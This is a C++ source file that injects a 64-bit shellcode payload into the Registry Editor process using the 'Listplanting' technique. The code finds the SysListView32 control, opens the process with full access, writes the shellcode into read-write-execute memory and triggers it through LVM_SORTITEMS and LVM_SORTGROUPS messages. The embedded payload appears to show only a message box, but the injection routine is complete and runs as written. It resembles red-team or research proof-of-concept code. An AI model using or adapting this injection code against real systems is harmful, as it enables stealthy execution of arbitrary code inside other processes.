#include <windows.h>
#include <commctrl.h>
#include <iostream>
#pragma comment (lib, "user32.lib")

unsigned char my_payload[] =
// 64-bit Listplanting messagebox
"\xfc\x48\x81\xe4\xf0\xff\xff\xff\xe8\xd0\x00\x00\x00\x41"
"\x51\x41\x50\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60"
"\x3e\x48\x8b\x52\x18\x3e\x48\x8b\x52\x20\x3e\x48\x8b\x72"
"\x50\x3e\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9\x48\x31\xc0\xac"
"\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2"
"\xed\x52\x41\x51\x3e\x48\x8b\x52\x20\x3e\x8b\x42\x3c\x48"
"\x01\xd0\x3e\x8b\x80\x88\x00\x00\x00\x48\x85\xc0\x74\x6f"
"\x48\x01\xd0\x50\x3e\x8b\x48\x18\x3e\x44\x8b\x40\x20\x49"
"\x01\xd0\xe3\x5c\x48\xff\xc9\x3e\x41\x8b\x34\x88\x48\x01"
"\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41\x01"
"\xc1\x38\xe0\x75\xf1\x3e\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd6\x58\x3e\x44\x8b\x40\x24\x49\x01\xd0\x66\x3e\x41"
"\x8b\x0c\x48\x3e\x44\x8b\x40\x1c\x49\x01\xd0\x3e\x41\x8b"
"\x04\x88\x48\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58"
"\x41\x59\x41\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41"
"\x59\x5a\x3e\x48\x8b\x12\xe9\x49\xff\xff\xff\x5d\x49\xc7"
"\xc1\x00\x00\x00\x00\x3e\x48\x8d\x95\x1a\x01\x00\x00\x3e"
"\x4c\x8d\x85\x25\x01\x00\x00\x48\x31\xc9\x41\xba\x45\x83"
"\x56\x07\xff\xd5\xbb\xe0\x1d\x2a\x0a\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x4c\x69\x73\x74\x70\x6c\x61\x6e\x74\x69\x6e\x67\x21"
"\x00\x3d\x5e\x2e\x2e\x5e\x3d\x00";

int main(int argc, char* argv[]) {
    HANDLE ph;
    DWORD pid;
    LPVOID mem;
    BOOL result;
    DWORD lastError;
    LRESULT sendResult;

    // find windows
    std::cout << "Searching for Registry Editor window..." << std::endl;
    HWND wpw = FindWindow(NULL, "Registry Editor");
    if (wpw) {
        std::cout << "Found Registry Editor window" << std::endl;
    }
    else {
        lastError = GetLastError();
        std::cout << "ERROR: Failed to find Registry Editor window. Error code: " << lastError << std::endl;
        return 1;
    }

    std::cout << "Searching for SysListView32 control..." << std::endl;
    HWND hw = FindWindowEx(wpw, 0, "SysListView32", 0);
    if (hw) {
        std::cout << "Found SysListView32 control" << std::endl;
    }
    else {
        lastError = GetLastError();
        std::cout << "ERROR: Failed to find SysListView32 control. Error code: " << lastError << std::endl;
        return 1;
    }

    // obtain the process id and try to open process
    std::cout << "Getting process ID..." << std::endl;
    GetWindowThreadProcessId(hw, &pid);
    std::cout << "Found process ID: " << pid << std::endl;

    std::cout << "Opening process handle..." << std::endl;
    ph = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (ph) {
        std::cout << "Successfully opened process handle" << std::endl;
    }
    else {
        lastError = GetLastError();
        std::cout << "ERROR: Failed to open process. Error code: " << lastError << std::endl;
        return 1;
    }

    // allocate RWX memory
    std::cout << "Allocating executable memory in target process..." << std::endl;
    mem = VirtualAllocEx(ph, NULL, sizeof(my_payload), MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (mem) {
        std::cout << "Memory allocated at address: " << mem << std::endl;
    }
    else {
        lastError = GetLastError();
        std::cout << "ERROR: Failed to allocate memory. Error code: " << lastError << std::endl;
        CloseHandle(ph);
        return 1;
    }

    // copy payload
    std::cout << "Writing payload to target process memory..." << std::endl;
    result = WriteProcessMemory(ph, mem, my_payload, sizeof(my_payload), NULL);
    if (result) {
        std::cout << "Successfully wrote " << sizeof(my_payload) << " bytes to target process" << std::endl;
    }
    else {
        lastError = GetLastError();
        std::cout << "ERROR: Failed to write memory. Error code: " << lastError << std::endl;
        VirtualFreeEx(ph, mem, 0, MEM_DECOMMIT | MEM_RELEASE);
        CloseHandle(ph);
        return 1;
    }

    // Try SendMessage first to see if it works
    std::cout << "Sending LVM_SORTITEMS message..." << std::endl;
    sendResult = SendMessage(hw, LVM_SORTITEMS, 0, (LPARAM)mem);
    std::cout << "SendMessage result: " << sendResult << std::endl;

    // trigger payload with PostMessage as in original code
    std::cout << "Sending message via PostMessage..." << std::endl;
    result = PostMessage(hw, LVM_SORTITEMS, 0, (LPARAM)mem);
    if (result) {
        std::cout << "PostMessage succeeded" << std::endl;
    }
    else {
        lastError = GetLastError();
        std::cout << "ERROR: Failed to post message. Error code: " << lastError << std::endl;
    }

    // Also try LVM_SORTGROUPS as a bonus
    std::cout << "Trying LVM_SORTGROUPS..." << std::endl;
    PostMessage(hw, LVM_SORTGROUPS, 0, (LPARAM)mem);

    // Add a delay to ensure the payload has time to execute
    Sleep(1000);

    // free memory
    std::cout << "Cleaning up resources..." << std::endl;
    VirtualFreeEx(ph, mem, 0, MEM_DECOMMIT | MEM_RELEASE);
    CloseHandle(ph);

    std::cout << "Process completed" << std::endl;
    return 0;
}